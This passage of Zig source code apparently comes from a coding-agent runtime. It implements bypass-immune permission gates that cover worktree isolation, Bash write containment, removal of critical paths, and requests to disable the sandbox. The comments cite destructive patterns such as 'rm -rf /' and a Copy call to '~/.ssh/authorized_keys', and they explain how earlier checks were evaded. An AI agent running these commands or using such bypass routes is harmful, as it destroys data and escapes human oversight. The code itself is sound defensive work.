    const main_checkout = worktree_isolation.protectedCheckout() orelse "the main checkout";
    return std.fmt.allocPrint(
        allocator,
        "{s} is blocked by the worktree isolation checks: this session is isolated in the worktree {s}, " ++
            "and the path targets the main checkout {s}. Write the file inside the worktree instead; to change it " ++
            "in the main checkout, the user must edit it themselves or start a session there.",
        .{ tool_name, worktree, main_checkout },
    );
}

/// Bypass-immune gate for the two worktree-isolation checks that read COMMAND
/// TEXT rather than a path argument: git redirects and command shape.
///
/// Docs (worktrees, "How Claude Code enforces isolation") describe both as
/// applying to "a Bash or Monitor command", and say of the second: "You can't
/// turn this check off." So this sits with `pathSafetyGate` and
/// `sandboxDisableGate`, above every approval short-circuit and above the
/// yolo/`danger-full-access` bypass that `authorizeToolBounds` honours --
/// the same placement, and for the same reason, as the file-edit half of the
/// isolation check inside that function. `permissions.allow: ["Bash"]` does
/// not reach it either: a session that asked for `--worktree` asked for its
/// main checkout to stay untouched whatever it later allows.
///
/// All the judgement lives in `worktree_isolation.judgeCommand`; this is the
/// seam that finds the command text and shapes the documented refusal.
fn worktreeCommandGate(ctx: *ToolExecContext, name: []const u8, args: []const u8, start: i64) !?ToolTrace {
    // PowerShell is deliberately absent: "For PowerShell commands, Claude
    // Code applies only the working-directory check."
    if (!matchesToolName(name, &.{ "shell", "Bash", "bash", "Monitor", "monitor" })) return null;
    const command = arg_parse.getArg(args, "command") orelse return null;
    const refusal = worktree_isolation.judgeCommand(ctx.cwd, ctx.additional_directories, command) orelse return null;

    sandbox_mod.recordViolation();
    const output = try std.fmt.allocPrint(
        ctx.allocator,
        "This session is isolated in the worktree {s}, but this command {s}. Refusing to run it — " ++
            "a worktree-isolated session's git operations must target its own worktree. " ++
            "Split it into plain, separate commands and run them from {s}.",
        .{ ctx.cwd, refusal.reason(), ctx.cwd },
    );
    const trace = try buildToolTrace(ctx.allocator, name, args, .BLOCKED, .blocked, false, 0, output);
    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
    return trace;
}

/// The working-directory floor on where a Bash command's WRITE may land.
///
/// Docs (permissions, "Redirections"): "Claude Code also checks the files a
/// `tee` command writes ... The check covers your `Edit` allow and deny
/// rules, protected paths, and the working directories. An allow rule such as
/// `Bash(tee *)` doesn't cover a destination outside the working directories."
///
/// That sentence is about a floor, not a rule, which is why this is a gate
/// and not another branch of the rule tier:
/// `bash_segment_permission.evaluateFileAccess` consults the rule store and
/// nothing else, so with `allow: ["Bash(tee:*)"]` and no `Edit` rule in the
/// settings there was no containment test on the destination ANYWHERE --
/// `echo x | tee ../outside.log` simply ran. The only thing that used to
/// contain a Bash write target was the Seatbelt `workspace-write` profile,
/// and that profile now wraps a shell only when shell isolation is actually
/// requested, so a default session had nothing left.
///
/// Placed beside `criticalPathRemovalGate` and `worktreeCommandGate` and read
/// exactly like them: ABOVE every approval short-circuit (hook `allow`, rule
/// `.allow`, acceptEdits, session grant, the yolo / `bypassPermissions`
/// bypass), because a tier is advice a bypass skips and a floor is not. It
/// is a PROMPT wherever somebody can be asked -- "doesn't cover" means the
/// allow rule did not answer the question, not that the answer is no -- and a
/// refusal in a run with no approver, which is the row the benchmark
/// scenario and every `-p` run exercise.
///
/// What the floor DOES take an answer from, so it is not a refusal with no
/// way out: `--add-dir` / `additionalDirectories`, and an `Edit` rule naming
/// the destination -- the first sentence above lists "your `Edit` allow and
/// deny rules" in the same breath as "the working directories", and only the
/// `Bash` rule is the one it goes on to say does not cover a destination.
/// `ctx.permission_rules` is passed in for exactly that, and
/// `bash_write_containment` asks it the narrow pattern-only question (a bare
/// `Edit` is the FILE TOOLS' grant and does not stand this floor down; the
/// module comment carries the black-box evidence for both halves).
/// `permissions.blockWritesOutsideWorkingDirectories` is deliberately not
/// read: its own entry says it "doesn't limit shell commands", and the
/// reference's behaviour does not change when it is set.
///
/// `core/bash_write_containment.zig` decides what the command writes and
/// whether it lands outside; this function only turns its verdict into the
/// approval flow.
fn bashWriteContainmentGate(ctx: *ToolExecContext, name: []const u8, args: []const u8, start: i64) !?ToolTrace {
    // The same tool set the two gates beside it use: `Monitor` runs a
    // model-supplied command string through the same shell, so its writes land
    // in the same places.
    if (!matchesToolName(name, &.{ "shell", "Bash", "bash", "Monitor", "monitor" })) return null;
    const command = arg_parse.getArg(args, "command") orelse return null;

    var scratch: [std.fs.max_path_bytes]u8 = undefined;
    const finding = (try bash_write_containment.judgeCommand(
        ctx.allocator,
        ctx.cwd,
        ctx.additional_directories,
        ctx.permission_rules,
        command,
        &scratch,
    )) orelse return null;

    var stdin_prompt_token: u8 = 0;
    const approver = effectiveApproval(ctx.*, &stdin_prompt_token);
    if (approver.prompt == null or approver.ctx == null) {
        const output = try std.fmt.allocPrint(
            ctx.allocator,
            "{s} denied by the working-directory check: {s} '{s}' resolves outside the working directories, and no allow rule covers a destination outside them. " ++
                "Write inside {s} instead, or ask the user to start the session with --add-dir for that location or to add an Edit allow rule naming it.",
            .{ name, finding.origin.describe(), finding.target, ctx.cwd },
        );
        notePermissionDenial(ctx.*, name, args, output, .mode_verdict);
        const trace = try buildToolTrace(ctx.allocator, name, args, .BLOCKED, .blocked, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    const shown = command[0..@min(command.len, 240)];
    const message = try std.fmt.allocPrint(
        ctx.allocator,
        "{s} '{s}' is outside the working directories.\n  command: {s}\nAllow this write?",
        .{ finding.origin.describe(), finding.target, shown },
    );
    defer ctx.allocator.free(message);

    const approval = try approval_mod.evaluate(
        "manual",
        .HIGH,
        true,
        effectiveInteractive(ctx.*),
        false,
        false, // yolo_mode deliberately false: this floor is bypass-immune
        approver.ctx,
        approver.prompt,
        message,
    );
    if (!approval.approved) {
        const output = try std.fmt.allocPrint(
            ctx.allocator,
            "{s} denied by the working-directory check: {s} '{s}' resolves outside the working directories and the user did not approve it.",
            .{ name, finding.origin.describe(), finding.target },
        );
        notePermissionDenial(ctx.*, name, args, output, denialOrigin(approval));
        const trace = try buildToolTrace(ctx.allocator, name, args, .BLOCKED, approval.state, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }
    // Approved for THIS call only, deliberately not recorded in
    // `session_approved_tools`: a blanket grant on the tool name is what the
    // floor exists to sit above.
    return null;
}

/// Bypass-immune floor for a Bash `rm`/`rmdir` whose target is a critical
/// path.
///
/// Docs (permission-modes, "Critical paths"): "Claude Code checks these
/// commands before they run, and no allow rule approves one whose target it
/// recognizes as a critical path. ... An allow rule or `PreToolUse` hook
/// can't approve one even in the permission modes that skip other prompts."
///
/// That is the definition of a floor rather than a risk tier, so this sits
/// beside `pathSafetyGate` and `sandboxDisableGate`, ABOVE every approval
/// short-circuit (hook `allow`, rule `.allow`, acceptEdits auto-allow,
/// session grant, tiered-auto default) and above the yolo /
/// `danger-full-access` bypass. `approval.evaluate` is handed
/// `yolo_mode = false` deliberately, for the same reason the two gates beside
/// it do.
///
/// zcode's previous shape was a risk INPUT: `bash_security
/// .checkDestructiveCommands` matched three substrings (`rm -rf /`,
/// `rm -fr /`, `rm -rf ~`) and returned `.risk_level = .high`, which
/// `tools/shell.zig` only refuses at `.blocked`. So `bypassPermissions`, a
/// `Bash(rm:*)` allow rule and the `danger-full-access` profile each
/// authorized the call ahead of execution, and the substring match knew
/// nothing about the working directory in the first place. The judgement now
/// lives in `core/critical_paths.zig`, which resolves targets.
///
/// Per-mode outcome, from "Critical-path removals in each permission mode"
/// and the table under "Time limits and denials in auto and bypassPermissions
/// modes":
///
///   * `dontAsk` -> denied outright, in every surface.
///   * anywhere a human can be asked -> asked, `bypassPermissions` included.
///   * a `-p` run or Agent SDK session with no prompt route -> "denies it".
///     That is the row the benchmark scenario exercises, and it is why
///     non-interactive means refuse rather than run.
///
/// The documented escape hatch is honoured, and only from the LAUNCH
/// environment the way the docs require ("Claude Code reads the variable from
/// the launch environment only"): `CLAUDE_CODE_EVEN_MORE_DANGEROUSLY_SKIP_PERMISSIONS=1`
/// in `bypassPermissions` mode. The three narrower ones ride into
/// `critical_paths.Context`, because they turn off individual TABLE ROWS
/// rather than the whole floor.
fn criticalPathRemovalGate(ctx: *ToolExecContext, name: []const u8, args: []const u8, start: i64) !?ToolTrace {
    // "The check applies to `rm` and `rmdir`" in Bash commands. `Monitor`
    // runs a command string through the same shell, so it is covered too --
    // the same tool set `worktreeCommandGate` uses, and for the same reason.
    if (!matchesToolName(name, &.{ "shell", "Bash", "bash", "Monitor", "monitor" })) return null;
    const command = arg_parse.getArg(args, "command") orelse return null;

    const mode = permission_decision.modeFromString(gateApprovalMode(ctx.*));

    // "To run Bash `rm` and `rmdir` commands that target critical paths with
    // no prompt in `bypassPermissions` mode". Scoped to that mode exactly as
    // documented, so the variable cannot switch the floor off in a session
    // that never asked for bypass.
    if (mode == .bypassPermissions and env_mod.isEnvTruthy(EVEN_MORE_DANGEROUS_ENV)) return null;

    var scratch: [std.fs.max_path_bytes]u8 = undefined;
    const finding = critical_paths.judgeCommand(.{
        .cwd = ctx.cwd,
        .home = env_mod.getenv("HOME"),
        .additional_dirs = ctx.additional_directories,
        .allow_substitution_target = env_mod.isEnvTruthy(DISABLE_SUBSTITUTION_RM_ENV),
        .allow_inline_shell_path = env_mod.isEnvTruthy(DISABLE_INLINE_SHELL_RM_ENV),
        .allow_mounted_drive = env_mod.isEnvTruthy(DISABLE_MOUNTED_DRIVE_RM_ENV),
    }, command, &scratch) orelse return null;

    const detail = try formatCriticalPathDetail(ctx.allocator, finding);
    defer ctx.allocator.free(detail);

    // `dontAsk` "denies it" outright. Everywhere else the question is whether
    // there is an approver at all -- and `effectiveApproval`, not
    // `ctx.interactive`, is what answers it, because the documented `-p` row
    // is "Your `--permission-prompt-tool` or `canUseTool` callback decides.
    // With neither, or under `--permission-prompts none`, denies it". Both of
    // those arrive here as the SDK relay, and `--permission-prompts none`
    // arrives as `noApprovalSurface`, which `effectiveApproval` already
    // returns an empty approver for.
    var stdin_prompt_token: u8 = 0;
    const approver = if (mode == .dontAsk)
        EffectiveApproval{ .ctx = null, .prompt = null }
    else
        effectiveApproval(ctx.*, &stdin_prompt_token);

    if (approver.prompt == null or approver.ctx == null) {
        const output = try std.fmt.allocPrint(
            ctx.allocator,
            "Bash denied by the critical-path check: {s}. No allow rule, permission mode or PreToolUse hook approves a removal whose target is a critical path, and there is nobody to ask in this run. " ++
                "Remove a specific path inside the working directory instead, or ask the user to run the command in their own shell.",
            .{detail},
        );
        notePermissionDenial(ctx.*, name, args, output, .mode_verdict);
        const trace = try buildToolTrace(ctx.allocator, name, args, .BLOCKED, .blocked, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    const shown = command[0..@min(command.len, 240)];
    const message = try std.fmt.allocPrint(
        ctx.allocator,
        "Critical-path removal: {s}.\n  command: {s}\nAllow this removal?",
        .{ detail, shown },
    );
    defer ctx.allocator.free(message);

    const approval = try approval_mod.evaluate(
        "manual",
        .HIGH,
        true,
        effectiveInteractive(ctx.*),
        false,
        false, // yolo_mode deliberately false: this floor is bypass-immune
        approver.ctx,
        approver.prompt,
        message,
    );
    if (!approval.approved) {
        const output = try std.fmt.allocPrint(
            ctx.allocator,
            "Bash denied by the critical-path check: {s}. The user did not approve the removal. Remove a specific path inside the working directory instead.",
            .{detail},
        );
        notePermissionDenial(ctx.*, name, args, output, denialOrigin(approval));
        const trace = try buildToolTrace(ctx.allocator, name, args, .BLOCKED, approval.state, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }
    // Approved for THIS call only. Deliberately not recorded in
    // `session_approved_tools`: a blanket grant on the tool name is exactly
    // what the floor exists to sit above.
    return null;
}

/// The reason half of a critical-path refusal. The two path kinds name the
/// resolved target, the shape kinds explain what the command would expand to.
fn formatCriticalPathDetail(allocator: std.mem.Allocator, finding: critical_paths.Finding) ![]u8 {
    if (finding.kind.namesPath()) {
        return std.fmt.allocPrint(
            allocator,
            "{s}: {s} (from the target '{s}')",
            .{ finding.kind.reason(), finding.resolved, finding.target },
        );
    }
    return std.fmt.allocPrint(
        allocator,
        "the target '{s}' is a critical path -- {s}",
        .{ finding.target, finding.kind.reason() },
    );
}

/// Bypass-immune gate for a bash call that asks to turn off its own sandbox.
///
/// Runs in `executeToolCall` ABOVE every approval short-circuit (hook `allow`,
/// rule `.allow`, acceptEdits auto-allow, session grant, tiered-auto default),
/// the same placement `pathSafetyGate` uses and for the same reason: a tier is
/// advice that a bypass can skip, a gate is not. Yolo does not bypass it.
///
/// Outcomes:
///   - not a bash call, or no `dangerouslyDisableSandbox` -> null, untouched.
///   - admin locked the sandbox, or the session profile already grants full
///     access -> null; there is nothing to authorize (the existing
///     `ignored_by_policy` note covers the locked case).
///   - nobody can be asked (headless, `--permission-prompts none`) -> null
///     with the flag left false: the command still runs, under the SESSION
///     profile, and `runApprovedToolTrace` tells the model the override was
///     dropped. Failing closed here means dropping the override, not the call.
///   - the user declines -> a finished BLOCKED trace.
///   - the user approves -> null, with `ctx.sandbox_override_approved` set so
///     `resolveBashSandboxProfile` will honour it for this call only.
fn sandboxDisableGate(ctx: *ToolExecContext, name: []const u8, args: []const u8, start: i64) !?ToolTrace {
    if (!matchesToolName(name, &.{ "shell", "Bash", "bash" })) return null;
    if (!arg_parse.sandboxDisableRequested(args)) return null;
    if (ctx.cfg.isManagedLocked("sandbox")) return null;
    // `sandbox.allowUnsandboxedCommands: false` ignores the parameter, so
    // there is nothing to authorize and nobody should be asked: prompting here
    // would offer the user a choice `resolveBashSandboxProfile` has already
    // taken away, and an approval would be recorded for an override that never
    // takes effect.
    if (!sandbox_settings.current().allow_unsandboxed_commands) return null;
    if (sandboxProfileGrantsFullAccess(ctx.cfg.sandbox)) return null;

    var stdin_prompt_token: u8 = 0;
    const approver = effectiveApproval(ctx.*, &stdin_prompt_token);
    if (!effectiveInteractive(ctx.*) or approver.prompt == null or approver.ctx == null) {
        return null;
    }

    const command = arg_parse.getArg(args, "command") orelse args;
    const shown = command[0..@min(command.len, 160)];
    const message = try std.fmt.allocPrint(
        ctx.allocator,
        "Sandbox-disable request: this Bash call asks to run with the sandbox DISABLED -- full host access, outside the workspace and outside the session's '{s}' profile.\n  command: {s}\nAllow this ONE command to run unsandboxed?",
        .{ ctx.cfg.sandbox, shown },
    );
    defer ctx.allocator.free(message);

    const approval = try approval_mod.evaluate(
        "manual",
        .HIGH,
        false,
        true,
        false,
        false, // yolo_mode deliberately false: this gate is bypass-immune
        approver.ctx,
        approver.prompt,
        message,
    );

    if (!approval.approved) {
        const output = try std.fmt.allocPrint(
            ctx.allocator,
            "dangerouslyDisableSandbox denied: the user did not approve running this command outside the '{s}' sandbox. Retry without dangerouslyDisableSandbox, or ask the user to change the session sandbox profile.",
            .{ctx.cfg.sandbox},
        );
        const trace = try buildToolTrace(ctx.allocator, name, args, .HIGH, approval.state, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    // Approved for THIS call only -- `ctx` is `executeToolCall`'s own copy.
    // An "always allow for this session" answer is deliberately NOT recorded
    // in `session_approved_tools`: a blanket grant on the bare tool name is
    // precisely what let this override through unseen in the first place, so
    // it is honoured once and the next unsandboxed call asks again.
    ctx.sandbox_override_approved = true;
    return null;
}

fn formatPermissionRuleReason(allocator: std.mem.Allocator, prefix: []const u8, matched: permission_rules_mod.Match) ![]u8 {
    var out = std_io.StringBuilder.init(allocator);
    errdefer out.deinit();
    const writer = out.writer();
    const rule = matched.rule;

    try writer.print("{s}: rule #{d} {s} tool={s}", .{
        prefix,
        matched.index + 1,
        rule.action.toString(),
        rule.tool,
    });
    if (rule.args_contains.len > 0) {
        try writer.print(" args_contains=\"{s}\"", .{rule.args_contains});
    } else {
        try writer.writeAll(" args_contains=<any>");
    }
    try writer.writeAll(" scope=");
    switch (rule.scope) {
        .global => try writer.writeAll("global"),
        .workspace => |path| try writer.print("workspace:{s}", .{path}),
    }
    if (rule.source_path.len > 0) {
        if (rule.source_line > 0) {
            try writer.print(" source={s}:{d}", .{ rule.source_path, rule.source_line });
        } else {
            try writer.print(" source={s}", .{rule.source_path});
        }
    }
    return out.toOwnedSlice();
}

const EffectiveApproval = struct { ctx: ?*anyopaque, prompt: ?ApprovalPromptFn };

/// Resolve which approver to use for a tool prompt. Non-interactive runs
/// have none (the gate auto-denies). Interactive runs prefer the
/// front-end's installed `approval_handler`; otherwise they fall back to
/// the built-in stdin approver bound to `stdin_token`. Single source of
/// truth for both the permission-rule prompt and the main approval gate.
/// cli-flags-missed-114/116/headless-sdk-13: has this session no approver at
/// all, so that anything which would otherwise prompt (the SDK host relay,
/// `--permission-prompt-tool`, or the local stdin prompt) is auto-denied
/// without ever asking?
///
/// Two documented switches say so, and `Config.noApprovalSurface` is the
/// single place that knows both: `--permission-prompts none` for one
/// headless run, and `permissions.denyInsteadOfPrompting` for every session
/// kind (bench-r7). `""`/`"host"` with the key unset behave as before -- the
/// predicate only ever REMOVES an approver, never adds one.
fn noApprovalSurface(ctx: ToolExecContext) bool {
    return ctx.cfg.noApprovalSurface();
}

fn effectiveApproval(ctx: ToolExecContext, stdin_token: *u8) EffectiveApproval {
    // "No approval surface" wins over EVERYTHING below, including the SDK
    // host relay: nobody answers, so no `can_use_tool` control_request is
    // ever emitted and no stdin prompt ever shown. This mirrors the
    // `!ctx.interactive` no-relay case two lines down, which already
    // produces exactly this auto-deny shape for a plain headless run. It is
    // also what makes `denyInsteadOfPrompting` skip the `canUseTool` host
    // and `--permission-prompt-tool` alike: both arrive here as
    // `ctx.sdk_relay`, which this returns before.
    if (noApprovalSurface(ctx)) return .{ .ctx = null, .prompt = null };
    // sdk-headless-05: a host-driven session (input-format stream-json) relays
    // permission prompts to the SDK host via `can_use_tool`. This wins over
    // everything below -- including the `!interactive` short-circuit -- because
    // the relay IS the (non-stdin) interactivity for a headless host-driven
    // run. Without it, a non-interactive run would auto-deny.
    if (ctx.sdk_relay) |relay| return .{ .ctx = relay.ctx, .prompt = relay.prompt };
    // bench-r14: a child runtime zcode spawned for itself is non-interactive
    // but its parent is not, and the parent is blocked inside this child's
    // turn loop on the same thread. Its approver is the one that can answer,
    // so it wins over the `!interactive` short-circuit below -- the same way
    // the SDK relay does, and for the same reason. See
    // `ToolExecContext.approval_delegate`.
    if (ctx.approval_delegate) |h| return .{ .ctx = h.ctx, .prompt = h.prompt };
    if (!ctx.interactive) return .{ .ctx = null, .prompt = null };
    if (ctx.approval_handler) |h| return .{ .ctx = h.ctx, .prompt = h.prompt };
    return .{ .ctx = @ptrCast(stdin_token), .prompt = stdinApprovalPromptWithCtx };
}

/// The interactivity flag the approval gate (`approval.evaluate`) runs under. A
/// host-driven session (sdk-headless-05 `sdk_relay` set) is "interactive" for
/// gate purposes -- the `can_use_tool` relay can produce a decision -- so the
/// gate must not auto-deny it on the `!interactive` short-circuit. A session
/// with no approval surface (`--permission-prompts none`, or
/// `permissions.denyInsteadOfPrompting`) overrides that back to
/// non-interactive (nobody answers, so the gate must auto-deny ask-tier
/// outcomes instead of trying to relay them).
///
/// A child runtime holding its parent's `approval_delegate` is "interactive"
/// for the same reason: the parent's handler can produce a decision, so the
/// gate must route the `ask` to it instead of auto-denying a call nobody was
/// ever asked about (bench-r14).
///
/// Otherwise it is `ctx.interactive` unchanged. Single source of truth so every
/// evaluate call site agrees with `effectiveApproval`.
fn effectiveInteractive(ctx: ToolExecContext) bool {
    if (noApprovalSurface(ctx)) return false;
    return ctx.interactive or ctx.sdk_relay != null or ctx.approval_delegate != null;
}

fn promptForPermissionRule(
    ctx: ToolExecContext,
    matched: permission_rules_mod.Match,
    name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
) !approval_mod.Decision {
    var stdin_prompt_token: u8 = 0;
    const approver = effectiveApproval(ctx, &stdin_prompt_token);

    var desc_buf: [4096]u8 = undefined;
    const tool_description = buildApprovalDescription(ctx.allocator, &desc_buf, name, args, risk);
    const rule_reason = try formatPermissionRuleReason(ctx.allocator, "permission rule asks before running tool", matched);
    defer ctx.allocator.free(rule_reason);
    const message = try std.fmt.allocPrint(ctx.allocator, "{s}\n{s}", .{ rule_reason, tool_description });
    defer ctx.allocator.free(message);

    return approval_mod.evaluate(
        askApprovalMode(ctx),
        risk,
        false,
        effectiveInteractive(ctx),
        false,
        ctx.yolo_mode,
        approver.ctx,
        approver.prompt,
        message,
    );
}

/// The approval mode an explicit `ask` evaluates under: "manual" for every
/// mode except `bypassPermissions`, which passes through as itself.
///
/// An `ask` -- from a permission rule, or from the segmented-Bash evaluator's
/// per-segment aggregation -- means "a human decides this one", so the mode's
/// ordinary tier-based ALLOW must NOT override it. `default` auto-approves the
/// LOW tier, so handing the effective mode straight to `approval.evaluate`
/// here would make an `ask Bash(...)` rule stop asking for every low-risk
/// command. "manual" (every tier asks) is the posture that honours the ask.
///
/// `bypassPermissions` is the one mode that must still win, because its whole
/// contract is "skips all permission checks". Pinning the literal "manual"
/// here is what hard-blocked every `&&` / `|` / `;` command in a bypass run,
/// while the byte-identical command inside one `bash -c '...'` subshell ran --
/// that is a single segment, so it never reached the segmented evaluator at
/// all. A posture one subshell defeats buys no safety, and it cost every
/// compound command in every unattended bypass run.
///
/// `yolo_mode` (`-y` / `--dangerously-skip-permissions`) is the same statement
/// by a different switch, and is passed to `evaluate` alongside this. The
/// gates that are bypass-immune BY DESIGN -- `sandboxDisableGate` and the
/// path-safety floor -- keep passing the literal and `false`, and are
/// deliberately not routed through here.
fn askApprovalMode(ctx: ToolExecContext) []const u8 {
    return askApprovalModeFor(gateApprovalMode(ctx));
}

/// `askApprovalMode`'s whole decision, over the mode string alone, so it is
/// directly testable without standing up a `ToolExecContext`.
fn askApprovalModeFor(mode: []const u8) []const u8 {
    if (permission_decision.modeFromString(mode) == .bypassPermissions) return mode;
    return "manual";
}

/// Bypass-immune path-safety gate for edit/write tools. Runs BEFORE the
/// yolo/sandbox short-circuit so a dangerous edit (.git/, .bashrc,
/// .claude/settings.json, ...) prompts or blocks even when yolo_mode is
/// set -- the only gate yolo does NOT win, mirroring reference step 1g
/// (permissions.ts:1252-1260, where safetyCheck is surfaced as an `ask`
/// that survives bypass mode).
///
/// Returns a blocked/denied ToolTrace when the path is unsafe and the
/// user does not approve (or cannot, in non-interactive runs). Returns
/// null when the tool is not an edit/write, the path is safe, or the
/// user approves the prompt (the call proceeds normally afterward).
/// Phase 10 Task 5 (memory-01): execution-time enforcement for the turn-end
/// memory-extraction fork. Returns a finished `deny` trace when the requested
/// tool call is outside the auto-memory allowlist, or null when the call may
/// proceed to the normal dispatch path. Only consulted when
/// `ctx.auto_mem_dir != null` (i.e. inside the extraction child). Ports
/// createAutoMemCanUseTool's runtime gate
/// (extractMemories.ts:171-222):
///   - Read/Grep/Glob: always allowed.
///   - Bash: allowed only when the command is non-mutating (read-only).
///   - Edit/Write/MultiEdit: allowed only when file_path/path is under the
///     auto-memory dir.
///   - anything else: denied.
///
/// Provenance: the gate's logic stays ported from createAutoMemCanUseTool.
/// Its four refusal messages sat inside that port and may have carried the
/// reference's wording, so on 2026-12-24 they were replaced with original
/// zcode text written from a functional description; see PROVENANCE.md.
fn autoMemGate(ctx: ToolExecContext, name: []const u8, args: []const u8, start: i64) !?ToolTrace {
    const mem_dir = ctx.auto_mem_dir orelse return null;

    // Read context tools are inherently safe.
    if (matchesToolName(name, &.{ "Read", "read", "file_read", "Grep", "grep", "Glob", "glob" })) {
        return null;
    }

    // Bash: only non-mutating (read-only) commands.
    if (matchesToolName(name, &.{ "Bash", "bash", "shell" })) {
        const command = arg_parse.getArg(args, "command") orelse args;
        if (!bash_security.isMutatingCommand(command)) return null;
        return try autoMemDenyTrace(
            ctx,
            name,
            args,
            start,
            "auto-memory extraction context: this command would change something, so it did not run. The shell here is for looking only: list, search and print files, nothing that writes or deletes.",
        );
    }

    // Edit/Write/MultiEdit: target must be inside the auto-memory dir.
    if (matchesToolName(name, &.{ "Edit", "edit", "file_edit", "Write", "write", "file_write", "MultiEdit", "multi_edit", "file_multi_edit" })) {
        const path = arg_parse.getArg(args, "file_path") orelse
            arg_parse.getArg(args, "path") orelse
            return try autoMemDenyTrace(ctx, name, args, start, "auto-memory extraction context: give the write a file_path, and point it inside the memory directory.");
        if (pathWithin(mem_dir, path)) return null;
        const reason = try std.fmt.allocPrint(
            ctx.allocator,
            "auto-memory extraction context: '{s}' is not under the memory directory '{s}'. Files can be created or changed here only inside that directory.",
            .{ path, mem_dir },
        );
        defer ctx.allocator.free(reason);
        return try autoMemDenyTrace(ctx, name, args, start, reason);
    }

    // Everything else (WebFetch, AgentRun, MCP, git, ...) is denied.
    return try autoMemDenyTrace(ctx, name, args, start, "auto-memory extraction context: this tool is not available here. You can read and search with Read, Grep, Glob and read-only Bash, and write with Edit, Write or MultiEdit inside the memory directory.");
}

/// Build a finished `deny` trace for an auto-mem-gated tool refusal.
fn autoMemDenyTrace(ctx: ToolExecContext, name: []const u8, args: []const u8, start: i64, reason: []const u8) !ToolTrace {
    const output = try ctx.allocator.dupe(u8, reason);
    const trace = try buildToolTrace(ctx.allocator, name, args, .BLOCKED, .blocked, false, 0, output);
    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
    return trace;
}

/// Phase 10 Task 6 (memory-05): execution-time enforcement for the per-session
/// memory summarizer fork. Returns a finished `deny` trace when the requested
/// tool call is outside the Read+Edit-on-the-notes-file allowlist, or null when
/// the call may proceed to the normal dispatch path. Only consulted when
/// `ctx.session_mem_file != null` (i.e. inside the summarizer child). Ports
/// createMemoryFileCanUseTool (SessionMemory/sessionMemory.ts:460-482):
///   - Read: always allowed (Edit requires a prior Read of the same file).
///   - Edit: allowed only when file_path equals the exact notes file.
///   - anything else: denied.
///
/// Provenance: the gate's logic stays ported. Its refusal message sat inside
/// that port, so on 2026-12-24 it was replaced with original zcode text
/// written from a functional description; see PROVENANCE.md.
fn sessionMemGate(ctx: ToolExecContext, name: []const u8, args: []const u8, start: i64) !?ToolTrace {
    const notes = ctx.session_mem_file orelse return null;
    const session_memory = @import("core/session_memory.zig");
    switch (session_memory.gate(notes, name, args)) {
        .allow => return null,
        .deny => {
            const reason = try std.fmt.allocPrint(
                ctx.allocator,
                "session-memory summarizer context: this step may touch one file, '{s}', and only with Read or Edit. Any other tool, or an edit to any other path, is refused.",
                .{notes},
            );
            defer ctx.allocator.free(reason);
            return try autoMemDenyTrace(ctx, name, args, start, reason);
        },
    }
}

/// True when `path` is `base` itself or a descendant of `base`. Tolerant of a
/// trailing separator on `base` (getAutoMemPath's override branches add one;
/// the default leaf does not). Pure string-prefix check matching
/// memory_gate.isAutoMemPath's child semantics, applied here without an
/// allocator so the hot dispatch path stays allocation-free.
fn pathWithin(base: []const u8, path: []const u8) bool {
    const base_trim = std.mem.trimEnd(u8, base, "/\\");
    if (base_trim.len == 0) return false;
    if (std.mem.eql(u8, path, base_trim)) return true;
    if (path.len > base_trim.len and
        std.mem.startsWith(u8, path, base_trim) and
        (path[base_trim.len] == '/' or path[base_trim.len] == '\\'))
    {
        return true;
    }
    return false;
}

/// `ctx` is taken by pointer so an approval can be recorded on it: returning
/// null means "proceed", but the handler-level floor in `tool_dispatch.zig`
/// and `tools/file.zig` has no way to tell "no sensitive path here" from "the
/// user approved this sensitive path" and used to refuse the operation anyway
/// -- the user answered two prompts and then got "requires explicit user
/// approval" from dispatch, with no way to complete a legitimate
/// `Delete(path=".git/index.lock")` at all. The verdict rides along on
/// `ctx.path_safety_approved` instead.
fn pathSafetyGate(ctx: *ToolExecContext, name: []const u8, args: []const u8, start: i64) !?ToolTrace {
    // Delegates to approval_mod so the floor sees the same tool set and the
    // same argument keys as workspace containment does. The previous shape --
    // `isEditTool` plus a `path`/`file_path` lookup -- missed two whole
    // classes: `Delete`/`Move`/`Copy` are not edit tools, and `Move(from=...)`
    // / `Copy(dst=...)` hide the dangerous side of the operation in a key a
    // two-key probe never reads.
    var hit_buf: [approval_mod.max_path_safety_hits]approval_mod.PathSafetyHit = undefined;
    const hits = approval_mod.pathSafetyVerdicts(name, args, &hit_buf);
    if (hits.len == 0) return null;

    // EVERY unsafe path is prompted for, not just the first. Stopping at the
    // first hit spoofed consent on the two-ended tools: `Copy(src=".git/x",
    // dst="~/.ssh/authorized_keys")` asked about the routine-looking `.git`
    // source, recorded a call-wide approval, and wrote the SSH destination
    // that no prompt ever named. Approving all of them is also what makes
    // `ctx.path_safety_approved` -- a single boolean the handler-level floor
    // reads to step aside -- a true statement about the whole call.
    for (hits) |hit| {
        const path = hit.path;
        const detail = switch (hit.verdict) {
            .safe => unreachable,
            .dangerous_dir => |dir| try std.fmt.allocPrint(ctx.allocator, "'{s}' ({s}=) is inside the sensitive directory '{s}'", .{ path, hit.key, dir }),
            .dangerous_file => |f| try std.fmt.allocPrint(ctx.allocator, "'{s}' ({s}=) is a sensitive file ({s})", .{ path, hit.key, f }),
            .suspicious_pattern => try std.fmt.allocPrint(ctx.allocator, "'{s}' ({s}=) contains a suspicious path pattern", .{ path, hit.key }),
        };
